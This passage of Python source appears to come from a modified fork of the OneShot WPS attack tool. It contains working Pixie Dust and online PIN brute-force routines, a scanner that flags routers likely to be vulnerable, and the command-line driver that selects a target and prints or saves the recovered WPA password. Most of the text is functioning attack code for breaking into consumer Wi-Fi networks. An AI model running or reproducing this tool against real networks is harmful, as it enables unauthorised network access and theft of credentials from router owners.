        if bssid and not pbc_mode:
            vendor = _get_vendor(bssid)
            vstr = f' ({vendor})' if vendor else ''
            print(f'{info} Target: {bssid}{vstr}')

        # Ensure pixiewps is installed before starting Pixie Dust
        if pixiemode and not pbc_mode:
            pxps_ver = _check_pixiewps()
            if pxps_ver is None:
                print(f'{err} pixiewps not found — install with: apt install pixiewps')
                print(f'{info} Pixie Dust cannot proceed without pixiewps. Skipping.')
                return False
            print(f'{info} Using {pxps_ver}')

        if pbc_mode:
            self.__wps_connection(bssid, pbc_mode=pbc_mode)
            bssid = self.connection_status.bssid
            pin = '<PBC mode>'
        elif store_pin_on_fail:
            try:
                self.__wps_connection(bssid, pin, pixiemode)
            except KeyboardInterrupt:
                print("\nAborting…")
                self.__savePin(bssid, pin)
                return False
        else:
            self.__wps_connection(bssid, pin, pixiemode)

        if self.connection_status.status == 'GOT_PSK':
            self.__credentialPrint(pin, self.connection_status.wpa_psk,
                                   self.connection_status.essid, bssid=bssid)
            if self.save_result:
                self.__saveResult(bssid, self.connection_status.essid, pin, self.connection_status.wpa_psk)
            if not pbc_mode:
                # Try to remove temporary PIN file
                filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                try:
                    os.remove(filename)
                except FileNotFoundError:
                    pass
            return True
        elif pixiemode:
            if self.pixie_creds.got_all():
                pixiedust_pin = self.__runPixiewps(showpixiecmd, pixieforce)
                if pixiedust_pin:
                    return self.single_connection(bssid, pin=pixiedust_pin, pixiemode=False, store_pin_on_fail=True)
                # Pixiewps exhausted both standard and --force modes without finding a PIN.
                # Suggest collecting a completely fresh set of handshake data because the AP's
                # random nonces change on every new WPS session.
                print(f'{warn} Pixie Dust failed — this AP may not be vulnerable, or the')
                print(f'         nonce data has expired. Re-run with -K to try a fresh session.')
                return False
            else:
                # Diagnose exactly which fields are missing so the user knows why Pixie Dust
                # cannot proceed.  The most common causes are:
                #   • Handshake stopped before M4 → E-Hash1/E-Hash2 never sent by AP
                #   • wpa_supplicant debug output format mismatch → fields not parsed
                missing = []
                if not self.pixie_creds.pke:     missing.append('PKE (AP public key)')
                if not self.pixie_creds.pkr:     missing.append('PKR (our public key)')
                if not self.pixie_creds.e_nonce: missing.append('E-Nonce (AP nonce)')
                if not self.pixie_creds.authkey: missing.append('AuthKey')
                if not self.pixie_creds.e_hash1: missing.append('E-Hash1')
                if not self.pixie_creds.e_hash2: missing.append('E-Hash2')
                last_m = self.connection_status.last_m_message
                print(f'{err} Pixie Dust data incomplete — missing: {", ".join(missing)}')
                if last_m < 4:
                    print(f'{warn} Handshake only reached M{last_m}. '
                          f'E-Hash1/E-Hash2 are sent by the AP in M4 — '
                          f'the exchange must progress to at least M4 for Pixie Dust to work.')
                    print(f'{info} Possible causes: AP rate-limiting WPS, weak signal, or '
                          f'AP already locked. Try moving closer or waiting before retrying.')
                else:
                    print(f'{info} Handshake reached M{last_m}. Run with -v to see raw '
                          f'wpa_supplicant output and verify the missing fields were transmitted.')
                return False
        else:
            if store_pin_on_fail:
                # Saving Pixiewps calculated PIN if can't connect
                self.__savePin(bssid, pin)
            return False

    def __first_half_bruteforce(self, bssid, f_half, delay=None):
        """
        @f_half — 4-character string
        """
        checksum = self.generator.checksum
        wps_fail_streak = 0
        while int(f_half) < 10000:
            t = int(f_half + '000')
            pin = '{}000{}'.format(f_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.isFirstHalfValid():
                print(f'{ok} First half found')
                return f_half
            elif self.connection_status.status == 'WPS_FAIL':
                wps_fail_streak += 1
                print(f'{err} WPS transaction failed (attempt {wps_fail_streak}) — re-trying PIN')
                if wps_fail_streak >= 3:
                    # AP is consistently failing — skip this PIN and move on
                    wps_fail_streak = 0
                    f_half = str(int(f_half) + 1).zfill(4)
                    self.bruteforce.registerAttempt(f_half)
                if delay:
                    time.sleep(delay)
                continue
            wps_fail_streak = 0
            f_half = str(int(f_half) + 1).zfill(4)
            self.bruteforce.registerAttempt(f_half)
            if delay:
                time.sleep(delay)
        print(f'{err} First half not found')
        return False

    def __second_half_bruteforce(self, bssid, f_half, s_half, delay=None):
        """
        @f_half — 4-character string
        @s_half — 3-character string
        """
        checksum = self.generator.checksum
        wps_fail_streak = 0
        while int(s_half) < 1000:
            t = int(f_half + s_half)
            pin = '{}{}{}'.format(f_half, s_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.last_m_message > 6:
                return pin
            elif self.connection_status.status == 'WPS_FAIL':
                wps_fail_streak += 1
                print(f'{err} WPS transaction failed (attempt {wps_fail_streak}) — re-trying PIN')
                if wps_fail_streak >= 3:
                    wps_fail_streak = 0
                    s_half = str(int(s_half) + 1).zfill(3)
                    self.bruteforce.registerAttempt(f_half + s_half)
                if delay:
                    time.sleep(delay)
                continue
            wps_fail_streak = 0
            s_half = str(int(s_half) + 1).zfill(3)
            self.bruteforce.registerAttempt(f_half + s_half)
            if delay:
                time.sleep(delay)
        return False

    def smart_bruteforce(self, bssid, start_pin=None, delay=None):
        if (not start_pin) or (len(start_pin) < 4):
            # Trying to restore previous session
            try:
                filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
                with open(filename, 'r') as file:
                    if input('[?] Restore previous session for {}? [n/Y] '.format(bssid)).lower() != 'n':
                        mask = file.readline().strip()
                    else:
                        raise FileNotFoundError
            except FileNotFoundError:
                mask = '0000'
        else:
            mask = start_pin[:7]

        try:
            self.bruteforce = BruteforceStatus()
            self.bruteforce.mask = mask
            if len(mask) == 4:
                f_half = self.__first_half_bruteforce(bssid, mask, delay)
                if f_half and (self.connection_status.status != 'GOT_PSK'):
                    self.__second_half_bruteforce(bssid, f_half, '001', delay)
            elif len(mask) == 7:
                f_half = mask[:4]
                s_half = mask[4:]
                self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            raise KeyboardInterrupt
        except KeyboardInterrupt:
            print("\nAborting…")
            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            print('[i] Session saved in {}'.format(filename))
            if args.loop:
                raise KeyboardInterrupt

    def cleanup(self):
        """ Cleanup method to close resources and remove temporary files. """
        try:
            if hasattr(self, 'retsock') and self.retsock:
                self.retsock.close()
            if hasattr(self, 'wpas') and self.wpas:
                self.wpas.terminate()
            if os.path.exists(self.res_socket_file):
                os.remove(self.res_socket_file)
            if os.path.exists(self.tempdir):
                shutil.rmtree(self.tempdir, ignore_errors=True)
            if os.path.exists(self.tempconf):
                os.remove(self.tempconf)
        except Exception as e:
            print(f"Error during cleanup: {e}")

    def __del__(self):
        pass


class WiFiScanner:
    """docstring for WiFiScanner"""
    def __init__(self, interface, vuln_list=None):
        self.interface = interface
        self.vuln_list = vuln_list

        reports_fname = os.path.dirname(os.path.realpath(__file__)) + '/reports/stored.csv'
        try:
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                # Skip header
                next(csvReader)
                self.stored = []
                for row in csvReader:
                    if len(row) >= 3:
                        self.stored.append(
                            (
                                row[1],   # BSSID
                                row[2]    # ESSID
                            )
                        )
        except (FileNotFoundError, StopIteration):
            self.stored = []

    def iw_scanner(self) -> Dict[int, dict]:
        """Parsing iw scan results"""
        def handle_network(line, result, networks):
            networks.append({
                'Security type': 'Unknown',
                'WPS': False,
                'WPS locked': False,
                'WPS2': False,
                'WPA3': False,
                'Model': '',
                'Model number': '',
                'Device name': '',
                'Manufacturer': '',
                'Serial': '',
                'ESSID': '',
                'Level': -100,
                'Channel': 0,
                'Band': '',
                'Freq': 0,
            })
            networks[-1]['BSSID'] = result.group(1).upper()

        def handle_essid(line, result, networks):
            if not networks:
                return
            try:
                d = result.group(1)
                networks[-1]['ESSID'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['ESSID'] = ''

        def handle_level(line, result, networks):
            if not networks:
                return
            networks[-1]['Level'] = int(float(result.group(1)))

        def handle_securityType(line, result, networks):
            if not networks:
                return
            sec = networks[-1]['Security type']
            if result.group(1) == 'capability':
                if 'Privacy' in result.group(2):
                    sec = 'WEP'
                else:
                    sec = 'Open'
            elif sec == 'WEP':
                if result.group(1) == 'RSN':
                    sec = 'WPA2'
                elif result.group(1) == 'WPA':
                    sec = 'WPA'
            elif sec == 'WPA':
                if result.group(1) == 'RSN':
                    sec = 'WPA/WPA2'
            elif sec == 'WPA2':
                if result.group(1) == 'WPA':
                    sec = 'WPA/WPA2'
            networks[-1]['Security type'] = sec

        def handle_wps(line, result, networks):
            if not networks:
                return
            networks[-1]['WPS'] = result.group(1)

        def handle_wpsLocked(line, result, networks):
            if not networks:
                return
            flag = int(result.group(1), 16)
            if flag:
                networks[-1]['WPS locked'] = True

        def handle_model(line, result, networks):
            if not networks:
                return
            d = result.group(1)
            try:
                networks[-1]['Model'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Model'] = d

        def handle_modelNumber(line, result, networks):
            if not networks:
                return
            d = result.group(1)
            try:
                networks[-1]['Model number'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Model number'] = d

        def handle_deviceName(line, result, networks):
            if not networks:
                return
            d = result.group(1)
            try:
                networks[-1]['Device name'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Device name'] = d

        def handle_manufacturer(line, result, networks):
            if not networks:
                return
            d = result.group(1).strip()
            try:
                networks[-1]['Manufacturer'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Manufacturer'] = d

        def handle_serial(line, result, networks):
            if not networks:
                return
            networks[-1]['Serial'] = result.group(1).strip()

        def handle_freq(line, result, networks):
            if not networks:
                return
            try:
                freq = int(result.group(1))
                networks[-1]['Freq'] = freq
                if 2412 <= freq <= 2484:
                    ch = (freq - 2412) // 5 + 1
                    if freq == 2484:
                        ch = 14
                    networks[-1]['Channel'] = ch
                    networks[-1]['Band'] = '2.4G'
                elif 5160 <= freq <= 5885:
                    networks[-1]['Channel'] = (freq - 5000) // 5
                    networks[-1]['Band'] = '5G'
                elif 5925 <= freq <= 7125:
                    networks[-1]['Channel'] = (freq - 5950) // 5
                    networks[-1]['Band'] = '6G'
                else:
                    networks[-1]['Channel'] = 0
                    networks[-1]['Band'] = '?'
            except (ValueError, TypeError):
                pass

        def handle_wpsv2(line, result, networks):
            if not networks:
                return
            networks[-1]['WPS2'] = True

        def handle_wpa3(line, result, networks):
            if not networks:
                return
            suites = result.group(1).upper()
            if 'SAE' in suites:
                sec = networks[-1]['Security type']
                if sec not in ('WPA3', 'WPA2/WPA3'):
                    networks[-1]['Security type'] = (
                        'WPA3' if sec in ('Unknown', 'Open') else 'WPA2/WPA3')
                networks[-1]['WPA3'] = True

        cmd = 'iw dev {} scan'.format(self.interface)
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                              stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        lines = proc.stdout.splitlines()
        networks = []
        matchers = {
            re.compile(r'BSS (\S+)( )?\(on \w+\)'): handle_network,
            re.compile(r'SSID: (.*)'): handle_essid,
            re.compile(r'signal: ([+-]?([0-9]*[.])?[0-9]+) dBm'): handle_level,
            re.compile(r'(capability): (.+)'): handle_securityType,
            re.compile(r'(RSN):\t [*] Version: (\d+)'): handle_securityType,
            re.compile(r'(WPA):\t [*] Version: (\d+)'): handle_securityType,
            re.compile(r'WPS:\t [*] Version: (([0-9]*[.])?[0-9]+)'): handle_wps,
            re.compile(r' [*] AP setup locked: (0x[0-9]+)'): handle_wpsLocked,
            re.compile(r' [*] Model: (.*)'): handle_model,
            re.compile(r' [*] Model Number: (.*)'): handle_modelNumber,
            re.compile(r' [*] Device name: (.*)'): handle_deviceName,
            re.compile(r' [*] Manufacturer: (.*)'): handle_manufacturer,
            re.compile(r' [*] Serial Number: (.*)'): handle_serial,
            re.compile(r'freq: (\d+)'): handle_freq,
            re.compile(r' [*] Version2: (\S+)'): handle_wpsv2,
            re.compile(r'.*Authentication suites: (.*)'): handle_wpa3,
        }

        for line in lines:
            if line.startswith('command failed:'):
                print(f'{err} Error: {line}')
                return False
            line = line.strip('\t')
            for regexp, handler in matchers.items():
                res = re.match(regexp, line)
                if res:
                    handler(line, res, networks)
                    break

        # Filtering non-WPS networks
        networks = list(filter(lambda x: bool(x['WPS']), networks))
        if not networks:
            return False

        # Sorting by signal level
        networks.sort(key=lambda x: x['Level'], reverse=True)

        # Putting a list of networks in a dictionary, where each key is a network number in list of networks
        network_list = {(i + 1): network for i, network in enumerate(networks)}

        # Printing scanning results as table
        def truncateStr(s, length, postfix='…'):
            """
            Truncate string with the specified length
            @s — input string
            @length — length of output string
            """
            if len(s) > length:
                k = length - len(postfix)
                s = s[:k] + postfix
            return s

        def colored(text, color=None):
            """Returns colored text"""
            _map = {
                'green':  '\033[92m',
                'red':    '\033[91m',
                'yellow': '\033[93m',
                'cyan':   '\033[96m',
                'white':  '\033[97m',
            }
            if color and color in _map:
                return '{}{}\033[00m'.format(_map[color], text)
            return text

        gen = WPSpin()

        print('Network marks: {} | {} | {} | {}'.format(
            colored('Likely vulnerable', color='green'),
            colored('WPS locked',        color='red'),
            colored('Already stored',    color='yellow'),
            colored('Known algorithm',   color='cyan'),
        ))
        print('Networks list:')
        print('{:<4} {:<18} {:<25} {:<9} {:<10} {:<5} {:<}'.format(
            '#', 'BSSID', 'ESSID', 'Sec.', 'Ch./Band', 'PWR', 'Vendor / WSC Model'))

        network_list_items = list(network_list.items())
        if args.reverse_scan:
            network_list_items = network_list_items[::-1]

        for n, network in network_list_items:
            number = f'{n}| '
            model_str = '{} {}'.format(network['Model'], network['Model number']).strip()
            essid = truncateStr(network['ESSID'], 25)

            # Channel / band column
            if network['Channel']:
                ch_band = 'ch{} {}'.format(network['Channel'], network['Band'])
            else:
                ch_band = '?'

            # Vendor: prefer WPS Manufacturer IE, fall back to OUI lookup
            vendor = network['Manufacturer'] or _get_vendor(network['BSSID'])
            vendor_model = (vendor + ' ' + model_str).strip()
            if not vendor_model:
                vendor_model = truncateStr(network['Device name'], 40)

            # WPS version tag
            wps_tag = ''
            if network['WPS']:
                wps_tag = '[WPS{}{}]'.format(
                    network['WPS'],
                    '.2' if network['WPS2'] else '')
            if network['WPA3']:
                wps_tag += '[WPA3]'

            sec_field = network['Security type'] + wps_tag
            line = '{:<4} {:<18} {:<25} {:<9} {:<10} {:<5} {:<}'.format(
                number, network['BSSID'], essid,
                sec_field, ch_band, network['Level'],
                truncateStr(vendor_model, 38))

            # Vulnerability likelihood
            suggested = gen._suggest(network['BSSID'])
            gen.algos['pinGeneric']['static'].clear()
            generic_only = set(suggested).issubset({'pin24', 'pin28', 'pin32'})
            has_specific = bool(suggested) and not generic_only
            model_vuln = bool(self.vuln_list and model_str and model_str in self.vuln_list)

            if (network['BSSID'], network['ESSID']) in self.stored:
                print(colored(line, color='yellow'))
            elif network['WPS locked'] or network['WPA3']:
                print(colored(line, color='red'))
            elif model_vuln or (has_specific and not network['WPS2']):
                print(colored(line, color='green'))
            elif has_specific:
                print(colored(line, color='cyan'))
            else:
                print(line)

        return network_list

    def prompt_network(self) -> str:
        os.system('clear')
        print(_load_banner())

        networks = self.iw_scanner()
        if not networks:
            print(f'{err} No WPS networks found.')
            print(f'{info} Tips: enable hotspot, toggle WiFi off, check location is on.')
            for i in range(4, -1, -1):
                sys.stdout.write(f'\r{info} Auto-restarting scan in [{i + 1}] second(s)…  ')
                sys.stdout.flush()
                time.sleep(1)
            print()
            return self.prompt_network()
        while 1:
            try:
                networkNo = input(f'{ask} Select target (press Enter to refresh): ')
                if networkNo.lower() in ('r', '0', ''):
                    return self.prompt_network()
                elif int(networkNo) in networks.keys():
                    net = networks[int(networkNo)]
                    return net['BSSID'], net.get('ESSID', '')
                else:
                    raise IndexError
            except Exception:
                print(f'{err} Invalid number')


def ifaceUp(iface, down=False):
    if down:
        action = 'down'
    else:
        action = 'up'
    cmd = 'ip link set {} {}'.format(iface, action)
    res = subprocess.run(cmd, shell=True, stdout=sys.stdout, stderr=sys.stdout)
    if res.returncode == 0:
        return True
    else:
        return False


def die(msg):
    sys.stderr.write(msg + '\n')
    sys.exit(1)


def usage():
    return """
OneShot 0.0.2 (c) 2017 rofl0r, modded by Gtajisan 

%(prog)s <arguments>

Required arguments:
    -i, --interface=<wlan0>  : Name of the interface to use

Optional arguments:
    -b, --bssid=<mac>        : BSSID of the target AP
    -p, --pin=<wps pin>      : Use the specified pin (arbitrary string or 4/8 digit pin)
    -K, --pixie-dust         : Run Pixie Dust attack
    -B, --bruteforce         : Run online bruteforce attack
    --push-button-connect    : Run WPS push button connection

Advanced arguments:
    -d, --delay=<n>          : Set the delay between pin attempts [0]
    -w, --write              : Write AP credentials to the file on success
    -F, --pixie-force        : Run Pixiewps with --force option (bruteforce full range)
    -X, --show-pixie-cmd     : Always print Pixiewps command
    --vuln-list=<filename>   : Use custom file with vulnerable devices list ['vulnwsc.txt']
    --iface-down             : Down network interface when the work is finished
    -l, --loop               : Run in a loop
    -r, --reverse-scan       : Reverse order of networks in the list of networks. Useful on small displays
    --mtk-wifi               : Activate MediaTek Wi-Fi interface driver on startup and deactivate it on exit
                               (for internal Wi-Fi adapters implemented in MediaTek SoCs). Turn off Wi-Fi in the system settings before using this.
    -v, --verbose            : Verbose output

Example:
    %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K
"""


if __name__ == '__main__':
    # Integrity check — script will not run if developer info is tampered with
    _verify_banner_integrity()

    import argparse

    parser = argparse.ArgumentParser(
        description='FARHAN-Shot 0.0.2 (c) 2017 rofl0r, modded by Gtajisan ',
        epilog='Example: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K'
        )

    parser.add_argument(
        '-i', '--interface',
        type=str,
        required=True,
        help='Name of the interface to use'
        )
    parser.add_argument(
        '-b', '--bssid',
        type=str,
        help='BSSID of the target AP'
        )
    parser.add_argument(
        '-p', '--pin',
        type=str,
        help='Use the specified pin (arbitrary string or 4/8 digit pin)'
        )
    parser.add_argument(
        '-K', '--pixie-dust',
        action='store_true',
        help='Run Pixie Dust attack'
        )
    parser.add_argument(
        '-F', '--pixie-force',
        action='store_true',
        help='Run Pixiewps with --force option (bruteforce full range)'
        )
    parser.add_argument(
        '-X', '--show-pixie-cmd',
        action='store_true',
        help='Always print Pixiewps command'
        )
    parser.add_argument(
        '-B', '--bruteforce',
        action='store_true',
        help='Run online bruteforce attack'
        )
    parser.add_argument(
        '--pbc', '--push-button-connect',
        action='store_true',
        help='Run WPS push button connection'
        )
    parser.add_argument(
        '-d', '--delay',
        type=float,
        help='Set the delay between pin attempts'
        )
    parser.add_argument(
        '-w', '--write',
        action='store_true',
        help='Write credentials to the file on success'
        )
    parser.add_argument(
        '--iface-down',
        action='store_true',
        help='Down network interface when the work is finished'
        )
    parser.add_argument(
        '--vuln-list',
        type=str,
        default=os.path.dirname(os.path.realpath(__file__)) + '/vulnwsc.txt',
        help='Use custom file with vulnerable devices list'
    )
    parser.add_argument(
        '-l', '--loop',
        action='store_true',
        help='Run in a loop'
    )
    parser.add_argument(
        '-r', '--reverse-scan',
        action='store_true',
        help='Reverse order of networks in the list of networks. Useful on small displays'
    )
    parser.add_argument(
        '--mtk-wifi',
        action='store_true',
        help='Activate MediaTek Wi-Fi interface driver on startup and deactivate it on exit '
             '(for internal Wi-Fi adapters implemented in MediaTek SoCs). '
             'Turn off Wi-Fi in the system settings before using this.'
    )
    parser.add_argument(
        '-v', '--verbose',
        action='store_true',
        help='Verbose output'
        )
    parser.add_argument(
        '--timeout',
        type=int,
        default=30,
        metavar='<seconds>',
        help='Per-connection WPS handshake timeout in seconds [30]'
    )

    args = parser.parse_args()

    if sys.hexversion < 0x03060F0:
        die("The program requires Python 3.6 and above")
    if os.getuid() != 0:
        die("Run it as root")

    if args.mtk_wifi:
        wmtWifi_device = Path("/dev/wmtWifi")
        if not wmtWifi_device.is_char_device():
            die("Unable to activate MediaTek Wi-Fi interface device (--mtk-wifi): "
                "/dev/wmtWifi does not exist or it is not a character device")
        wmtWifi_device.chmod(0o644)
        wmtWifi_device.write_text("1")

    if not ifaceUp(args.interface):
        die('Unable to up interface "{}"'.format(args.interface))

    # Warn if NetworkManager may grab the interface mid-session
    if _check_nm_running():
        print(f'{warn} NetworkManager is running and may interfere with wpa_supplicant.')
        print(f'{info} To prevent conflicts: sudo systemctl stop NetworkManager')
        print(f'{info} Or mark the interface unmanaged in /etc/NetworkManager/NetworkManager.conf')
        print()

    while True:
        android_network = AndroidNetwork()
        try:
            if isAndroid() is True:
                android_network.storeAlwaysScanState()
                android_network.disableWifi()

            if args.pbc:
                # PBC mode: no scan needed — start Companion and push button connect
                companion = Companion(args.interface, args.write, print_debug=args.verbose)
                companion.single_connection(pbc_mode=True)
            else:
                # Resolve BSSID via scan BEFORE starting wpa_supplicant (Companion)
                # so that iw scan can run on the interface without conflict.
                if not args.bssid:
                    try:
                        with open(args.vuln_list, 'r', encoding='utf-8') as file:
                            vuln_list = file.read().splitlines()
                    except FileNotFoundError:
                        vuln_list = []
                    scanner = WiFiScanner(args.interface, vuln_list)
                    if not args.loop:
                        print(f'{info} BSSID not specified (--bssid) — scanning for available networks')
                    network_info = scanner.prompt_network()
                    if network_info:
                        args.bssid = network_info[0]
                        args.ssid = network_info[1] if len(network_info) > 1 else None
                    else:
                        # No network selected / scan found nothing
                        if not args.loop:
                            break
                        else:
                            args.bssid = None
                            continue

                if args.bssid:
                    # Companion (wpa_supplicant) starts here, AFTER we have the target BSSID
                    companion = Companion(args.interface, args.write, print_debug=args.verbose)
                    if args.bruteforce:
                        companion.smart_bruteforce(args.bssid, args.pin, args.delay)
                    else:
                        companion.single_connection(
                            bssid=args.bssid,
                            ssid=getattr(args, 'ssid', None),
                            pin=args.pin,
                            pixiemode=args.pixie_dust,
                            showpixiecmd=args.show_pixie_cmd,
                            pixieforce=args.pixie_force
                        )

            if not args.loop:
                break
            else:
                args.bssid = None
        except KeyboardInterrupt:
            if args.loop:
                if input(f"\n{ask} Exit the script (otherwise continue to AP scan)? [N/y] ").lower() == 'y':
                    print(f"\n{info} Aborting…")
                    break
                else:
                    args.bssid = None
            else:
                print(f"\n{info} Aborting…")
                break
        finally:
            if isAndroid() is True:
                android_network.enableWifi()
    if args.iface_down:
        ifaceUp(args.interface, down=True)

    if args.mtk_wifi:
        wmtWifi_device.write_text("0")